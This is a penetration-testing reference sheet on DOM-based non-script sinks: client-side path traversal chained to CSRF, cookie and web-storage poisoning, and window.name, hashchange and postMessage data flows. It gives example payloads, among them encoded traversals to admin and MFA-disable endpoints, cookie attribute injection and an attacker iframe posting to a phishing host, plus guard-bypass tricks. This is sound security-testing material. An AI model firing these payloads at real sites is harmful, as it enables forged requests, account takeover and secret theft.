# DOM-Based Non-XSS Sinks

Attacker-controllable data flows from a **source** to a client-side **data sink**
that is dangerous but **does not execute script**: a `fetch`/XHR *path*,
`document.cookie`, `localStorage`/`sessionStorage`, `window.name`, or a
`hashchange`/`postMessage` handler that writes to one of those. You find these by
reading JS and tracing taint — the same discipline as DOM XSS (`../xss` `06`), but
the payoff is request forgery, state poisoning, and secret-read, not `alert(1)`.

Legend: `‹…›` · `▸` · `⚑` · `★`. If any of these sinks turns out to reach a
**script** sink, it's XSS → `../xss`.

---

## Sources (recap — same as DOM XSS)

`location`/`.href`/`.search`/`.hash`/`.pathname`, `document.URL`,
`document.referrer`, `window.name`, `document.cookie`, `postMessage` `event.data`,
`localStorage`/`sessionStorage`/IndexedDB, `history.state`, `fetch`/XHR responses
whose URL you influence, WebSocket/EventSource messages, form values read pre-submit.

The **non-script sinks** this file covers:

| Sink | Bug | §|
|------|-----|---|
| `fetch(url)` / `xhr.open(…,url)` **path** | client-side path traversal (CSPT) → CSRF/read | 1–2 |
| `script.src`, dynamic `import()` **path** | resource path traversal | 3 |
| `document.cookie =` | DOM cookie manipulation | 4 |
| `localStorage`/`sessionStorage`/IndexedDB write | storage manipulation | 5 |
| `window.name =` | cross-nav data channel | 6 |
| `onhashchange` → non-script sink | hashchange data flow | 7 |
| `postMessage` listener → non-script sink | postMessage data flow | 8 |

---

## 1. Client-Side Path Traversal (CSPT) ★

A source is placed into the **path** of a client-issued request; `../` (or its
encodings) reroutes that request to a different, attacker-chosen same-origin
endpoint. Because the request is issued by the app's own JS, it carries the
victim's cookies and whatever auth headers/CSRF token the JS attaches.

```js
// vulnerable client code:
fetch('/api/v1/items/' + itemId).then(r => r.json()).then(render);
// itemId from URL — attacker sets:
itemId = '..%2f..%2fuser%2fme'          // → /api/v1/user/me
itemId = '..%2f..%2f..%2fadmin%2fkeys'  // → /api/admin/keys
```
⚑ Use **encoded** traversal (`%2f`, `%2e%2e%2f`, `..%252f`) because the browser
normalizes raw `../` in a URL *before* the request; the app's routing may decode
differently. Test both. The source can be a path param, a `#hash`, a
`?param`, a stored value, or a `postMessage` field.
[Doyensec CSPT2CSRF research, 2024](https://blog.doyensec.com/2024/07/02/cspt2csrf.html) ·
[whitepaper](https://www.doyensec.com/resources/Doyensec_CSPT2CSRF_Whitepaper.pdf) ·
PortSwigger local-file-path-manipulation (the FileReader-filename variant is
related but distinct).

---

## 2. CSPT → CSRF (CSPT2CSRF) ★

The high-impact CSPT payoff: reroute a **state-changing** request (POST/PUT/DELETE,
or a GET that mutates) to a security-relevant endpoint. The forged request is
issued by the trusted app, so it **carries the CSRF token/cookies automatically**
— defeating CSRF defenses that assume the token proves intent.

```
# the app does: fetch('/api/reports/'+id, {method:'POST', headers:{'X-CSRF':tok}, credentials:'include'})
# attacker steers id so the POST lands on a sensitive endpoint:
?report=..%2f..%2faccount%2fmfa%2fdisable
?report=..%2f..%2fusers%2f‹victim›%2frole  (body/params permitting)
```
Doyensec's example reroutes to an MFA-disabling endpoint. Hunt both **GET sinks**
(read/trigger) and **POST sinks** (write). ⚑ Severity depends on the reachable
endpoint: a DELETE/role-change/MFA-toggle sink is **high**; a benign GET is low.
Pair with `../csrf` for the token-model context. Tooling: Doyensec
`CSPTBurpExtension` + playground.

### CSPT secret-read (GET sink)
If the fetched response is rendered/stored where you can read it, reroute to a
secret endpoint and exfiltrate the response (combine with a redirect/exfil in `07`).
```js
fetch('/api/doc/'+name).then(r=>r.text()).then(t=>out.innerHTML=t)  // name=../../admin/keys
```

---

## 3. Resource-path traversal (`script.src` / `import()`)

User-controlled path segment in a dynamically loaded **script/module** URL.
```js
import('/modules/' + name + '.js');      // name = ../../uploads/attacker
s.src = '/widgets/' + theme + '/main.js';
```
⚑ If you can steer it to a same-origin file whose content you influence (an upload,
a JSONP-ish endpoint, a reflected response served as JS), it executes → **XSS**,
hand to `../xss`. As a pure traversal (load an *unintended but static* script) it's
usually low unless it breaks a security assumption.

---

## 4. DOM-based cookie manipulation ★

A source is written into `document.cookie`, letting the attacker set or overwrite
cookie name/value **and attributes**.
```js
// vulnerable:
document.cookie = 'lang=' + decodeURIComponent(location.hash.slice(1));
// attacker (#value injects extra attributes / cookies):
#en; path=/; domain=.trusted.example
#x; Max-Age=0            // delete/evict a cookie
```
Impact paths:
▸ **Session fixation** — set a known session cookie before the victim authenticates.
▸ **Security-cookie shadowing / jar overflow** — write many or duplicate cookies to
evict or shadow a cookie the app reads by name (no `__Host-` guarantee on the
client-set one, but name collisions bite apps that read the first match).
▸ **Cache/parser confusion** — inject a cookie that changes a cache key or trips a
server-side cookie parser (chain to `../web-cache`, request smuggling).
▸ **Feed another client sink** — a cookie value later read into `innerHTML`/`eval`
(→ `../xss` G3) or into a redirect.
[PortSwigger: DOM-based cookie manipulation]. ⚑ Client-set cookies can't be
`HttpOnly`; you can't overwrite an existing `HttpOnly` cookie from JS, but you can
often add a **duplicate** (same name, different path/domain) that the app reads.

---

## 5. localStorage / sessionStorage / IndexedDB manipulation

A source is written into web storage and read back later into a sink.
```js
// vulnerable:
localStorage.setItem('returnTo', params.get('returnTo'));
// later page load:
location = localStorage.getItem('returnTo');        // → client-side open redirect (05)
out.innerHTML = localStorage.getItem('draft');      // → stored DOM XSS (../xss)
```
▸ **Stored client-side issue** — the write and the dangerous read are **different
page loads**; this is the client-side analogue of stored XSS/second-order. Test
the *read* surface, not just the echo.
▸ **State poisoning** — poison feature flags, cart, wizard steps, auth state kept
in storage → logic bypass.
⚑ Storage is origin-scoped and JS-readable; if you can write it via another bug
(open redirect carrying a value, a permissive `postMessage`, a prior XSS), you set
up persistence. If the later read is a *script* sink → `../xss`.

---

## 6. `window.name` data channel ★

`window.name` survives navigations and crosses origins, so it smuggles
attacker-controlled data into a page that reads it.
```js
// attacker page:
name = JSON.stringify({next:'//‹host›/phish', html:'‹markup›'});
location = 'https://trusted.example/consumer';
// consumer reads window.name into a sink:
location = JSON.parse(window.name).next;      // redirect (05)
box.innerHTML = JSON.parse(window.name).html; // → ../xss if markup executes
```
⚑ A **primitive**, not an impact by itself — it feeds a redirect, cookie, storage,
or HTML sink. Its value is being an attacker-controlled source with no URL
footprint (stealth) that also survives cross-origin hops.

---

## 7. `hashchange` data flow

An `onhashchange`/`popstate` handler routes `location.hash` into a non-script sink.
```js
onhashchange = () => {
  document.cookie = 'tab=' + location.hash.slice(1);   // → cookie manipulation (4)
  location = location.hash.slice(1);                    // → open redirect (5)
};
```
⚑ Fires on fragment change without a full navigation — good for self-contained PoCs
(a single link `page#//host` that triggers the handler). If the hash flows into
`innerHTML`/a script sink → `../xss` E12.

---

## 8. `postMessage` → non-script sink

A `message` listener with weak/absent origin checks writes `event.data` into a
non-script sink (navigation, cookie, storage, fetch path).
```js
// vulnerable listener:
addEventListener('message', e => { location = e.data.url; });   // no origin check
```
```html
<!-- attacker page -->
<iframe src="https://trusted.example/widget"
  onload="this.contentWindow.postMessage({url:'//‹host›/phish'},'*')"></iframe>
```
⚑ Weak checks to exploit: `e.origin.indexOf('trusted.example')>-1` (matches
`trusted.example.evil.com`), missing anchors, `startsWith` on a controllable
prefix, `*` target. If `event.data` reaches `innerHTML`/`eval` → `../xss` E6; here
it reaches a *data* sink → redirect/cookie/storage poisoning.

---

## 9. Client-side request forgery (generalization)

Any time client JS issues a **credentialed** request to a URL you influence
(`fetch(base+userControlled,{credentials:'include'})`), you can forge in-session
requests — CSPT (§1–2) is the path-traversal special case; also watch
query/body-derived URLs and `new Request(userUrl)`. The forged request runs with
the victim's session and whatever headers the app attaches, so it bypasses CSRF
tokens the same way CSPT2CSRF does.

---

## Finding these efficiently

1. **Burp DOM Invader** — tags sources, flags flows; covers postMessage and
   prototype-pollution; watch for flows into `fetch`/`cookie`/`location`, not just
   `innerHTML`.
2. **Grep the JS** for the sink list: `fetch(`, `XMLHttpRequest`, `.open(`,
   `document.cookie`, `localStorage`, `sessionStorage`, `window.name`,
   `addEventListener('message'`, `location`, `import(`.
3. **Trace the path**: for each `fetch`, is any segment attacker-controlled? Can
   `../` escape the intended prefix? (CSPT.)
4. **DevTools**: set a conditional breakpoint / monkeypatch to log sink writes:
   ```js
   const of=window.fetch; window.fetch=(u,o)=>{console.trace('FETCH',u,o);return of(u,o)};
   const cd=Object.getOwnPropertyDescriptor(Document.prototype,'cookie');
   Object.defineProperty(document,'cookie',{set(v){console.trace('COOKIE',v);return cd.set.call(this,v)},get(){return cd.get.call(this)}});
   ```
5. **Harmless canary first** in the source (`#zqx-canary`) and watch the Network
   tab / Application storage / cookie jar for where it lands.

---

## Bypass / evasion (DOM-sink family)

- **CSPT prefix/suffix guards** (`/api/` hardcoded prefix, `.json` suffix) → escape
  with enough `../`, and satisfy the suffix by appending `?x=.json` /
  `%23.json`(fragment) / a path param the router ignores.
- **Raw `../` normalized by the browser** → use `%2e%2e%2f`, double-encoding
  `..%252f`, or mixed `..%2f` so the server decodes but the browser doesn't
  pre-collapse.
- **Cookie name/attr filtering** → set a **duplicate** cookie on a different
  `path`/`domain` the app's first-match read will pick up.
- **Storage read sanitized** → poison a *different* key the sanitizer trusts, or
  one read by a library before sanitization.
- **postMessage origin check** → beat substring/`startsWith`/missing-anchor logic
  (see §8); if truly strict, this path is closed.
- **SameSite/credentials on the forged fetch** → CSPT uses the app's *own*
  same-origin request, so SameSite doesn't block it (that's the point vs classic
  CSRF). State this in the report.
